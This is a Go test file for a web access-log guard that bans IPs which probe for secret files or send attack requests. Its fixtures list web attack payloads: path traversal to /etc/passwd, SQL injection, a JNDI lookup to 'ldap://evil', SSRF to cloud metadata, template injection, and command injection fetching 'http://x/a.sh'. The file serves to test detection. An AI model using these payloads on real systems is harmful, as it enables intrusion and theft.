package service

import (
	"testing"
	"time"

	"github.com/1Panel-dev/1Panel/agent/app/dto"
)

func newTestGuard(cfg dto.WebsiteGuardConfig) *websiteGuardState {
	g := &websiteGuardState{
		loaded: true,
		cfg:    cfg,
		bans:   map[string]*dto.WebsiteGuardBan{},
		tracks: map[string]*guardTrack{},
	}
	g.compile()
	return g
}

func testLoc() *geoLoc { return &geoLoc{iso: "US", countryEn: "United States"} }

func TestGuardProbeAndAttackPatterns(t *testing.T) {
	probes := []string{
		"/.env", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/site.zip",
		"/phpmyadmin/index.php", "/xmlrpc.php", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
		"/actuator/env", "/cgi-bin/luci", "/phpinfo.php", "/.aws/credentials", "/shell.php",
		"/.github/workflows/ci.yml", "/.netrc", "/id_rsa", "/docker-compose.yml", "/web.config",
		"/appsettings.production.json", "/application-prod.yml", "/web-inf/web.xml", "/heapdump",
		"/nacos/v1/auth/users", "/druid/index.html", "/xxl-job-admin/toLogin", "/debug/pprof/", "/wls-wsat/coordinatorporttype",
	}
	for _, p := range probes {
		if !guardProbeRe.MatchString(p) {
			t.Errorf("probe not matched: %s", p)
		}
	}
	attacks := []string{
		"/index.php?file=../../../../etc/passwd",
		"/?id=1 union select 1,2,3",
		"/?x=${jndi:ldap://evil/a}",
		"/index.php?s=/index/\\think\\app/invokefunction",
		"/?q=<script>alert(1)</script>",
		"/cgi?cmd=;wget http://x/a.sh",
		"/app/..;/manager/html",
		"/download?f=a.php%00.jpg",
		"/?id=1%27%20or%20%271%27=%271",
		"/?id=1 into outfile '/tmp/a'",
		"/?u[$where]=1",
		"/?name={{7*7}}",
		"/?name=${7*7}",
		"/?c=''.__class__.__mro__[1].__subclasses__()",
		"/fetch?url=http://169.254.169.254/latest/meta-data/",
		"/fetch?url=gopher://127.0.0.1:6379/_x",
		"/?data=rO0ABXNy",
		"/?r=a%0d%0aSet-Cookie:x=1",
		"/ping?ip=1.1.1.1;cat%20/etc/issue",
		"/ping?ip=1.1.1.1;cat${IFS}x",
		"/?q=<img src=x onerror=1>",
	}
	for _, a := range attacks {
		if !guardAttackRe.MatchString(guardDecode(a)) {
			t.Errorf("attack not matched: %s", a)
		}
	}
	normal := []string{
		"/", "/index.html", "/api/v1/users?page=2", "/static/app.3f2a.js", "/blog/how-to-select-from-a-list",
		"/wp-content/uploads/2026/12/photo.jpg", "/environment", "/search?q=union+station", "/products/env-sensor",
		"/missing", "/assets/app.js.map", "/favicon.ico", "/api/orders/404", "/compose", "/druid", "/nacos/v1/cs/configs?dataId=a",
		"/api/users?filters[age][$gt]=18", "/list?a=1&&id=3", "/login?redirect=https://a.com/file", "/search?q=rock+and+roll+1=1st",
		"/docs/application-guide", "/metrics", "/v2/_catalog", "/.well-known/acme-challenge/x", "/files/a..b.txt",
	}
	for _, n := range normal {
		l := guardDecode(n)
		if guardProbeRe.MatchString(l) || guardAttackRe.MatchString(l) {
			t.Errorf("false positive: %s", n)
		}
	}
}

func TestGuardBansScannerAfterThreshold(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	g := newTestGuard(cfg)
	now := time.Now()
	ip := "203.0.113.7"
	for i := 0; i < cfg.MaxProbe-1; i++ {
		g.observe(ip, "a.com", "GET", "/.env", 404, now, testLoc)
	}
	if _, ok := g.bans[ip]; ok {
		t.Fatalf("banned too early")
	}
	g.observe(ip, "a.com", "GET", "/.git/config", 404, now, testLoc)
	b, ok := g.bans[ip]
	if !ok || b.Reason != guardReasonProbe || b.ExpireAt == 0 || len(b.Samples) == 0 {
		t.Fatalf("expected probe ban, got %+v", b)
	}
	if string(g.renderDeny()) == "" || !g.dirty {
		t.Fatalf("deny list not marked for rewrite")
	}
}

func TestGuardIgnoresServedPathsWhitelistAndOldLines(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.Whitelist = []string{"198.51.100.0/24"}
	g := newTestGuard(cfg)
	now := time.Now()
	// A site that really serves /xmlrpc.php (200) is not probing.
	for i := 0; i < 50; i++ {
		g.observe("203.0.113.8", "a.com", "POST", "/xmlrpc.php", 200, now, testLoc)
	}
	// Whitelisted range is never banned.
	for i := 0; i < 50; i++ {
		g.observe("198.51.100.9", "a.com", "GET", "/?a=../../etc/passwd", 403, now, testLoc)
	}
	// Lines older than the window (log history at startup) never ban.
	old := now.Add(-time.Duration(cfg.Window+60) * time.Second)
	for i := 0; i < 50; i++ {
		g.observe("203.0.113.9", "a.com", "GET", "/.env", 404, old, testLoc)
	}
	// Private addresses are exempt.
	for i := 0; i < 50; i++ {
		g.observe("192.168.1.5", "a.com", "GET", "/.env", 404, now, testLoc)
	}
	if len(g.bans) != 0 {
		t.Fatalf("unexpected bans: %v", g.bans)
	}
}

func TestGuardAttackBanAndExpiry(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.BanMinutes = 1
	g := newTestGuard(cfg)
	now := time.Now()
	for i := 0; i < cfg.MaxAttack; i++ {
		g.observe("203.0.113.10", "a.com", "GET", "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fe%2Fa%7D", 400, now, testLoc)
	}
	if b := g.bans["203.0.113.10"]; b == nil || b.Reason != guardReasonAttack {
		t.Fatalf("expected attack ban, got %+v", b)
	}
	g.expire(now.Add(2 * time.Minute).Unix())
	if len(g.bans) != 0 {
		t.Fatalf("ban did not expire")
	}
}

func TestGuardWindowSlides(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.Window = 60
	cfg.MaxProbe = 5
	g := newTestGuard(cfg)
	base := time.Now().Add(-50 * time.Second)
	// 4 probes, then a 5th 40s later: still inside the 60s window, so it bans.
	for i := 0; i < 4; i++ {
		g.observe("203.0.113.11", "a.com", "GET", "/.env", 404, base, testLoc)
	}
	if len(g.bans) != 0 {
		t.Fatal("banned below threshold")
	}
	g.observe("203.0.113.11", "a.com", "GET", "/.env", 404, base.Add(40*time.Second), testLoc)
	if b := g.bans["203.0.113.11"]; b == nil || b.Reason != guardReasonProbe {
		t.Fatalf("expected probe ban, got %+v", b)
	}
}

// Some services answer many 404s in normal use: they must never ban.
func TestGuardIgnoresPlainNotFound(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	g := newTestGuard(cfg)
	now := time.Now()
	for i := 0; i < 1000; i++ {
		g.observe("203.0.113.12", "a.com", "GET", "/api/items/missing", 404, now, testLoc)
	}
	if len(g.bans) != 0 {
		t.Fatalf("plain 404s banned: %v", g.bans)
	}
}
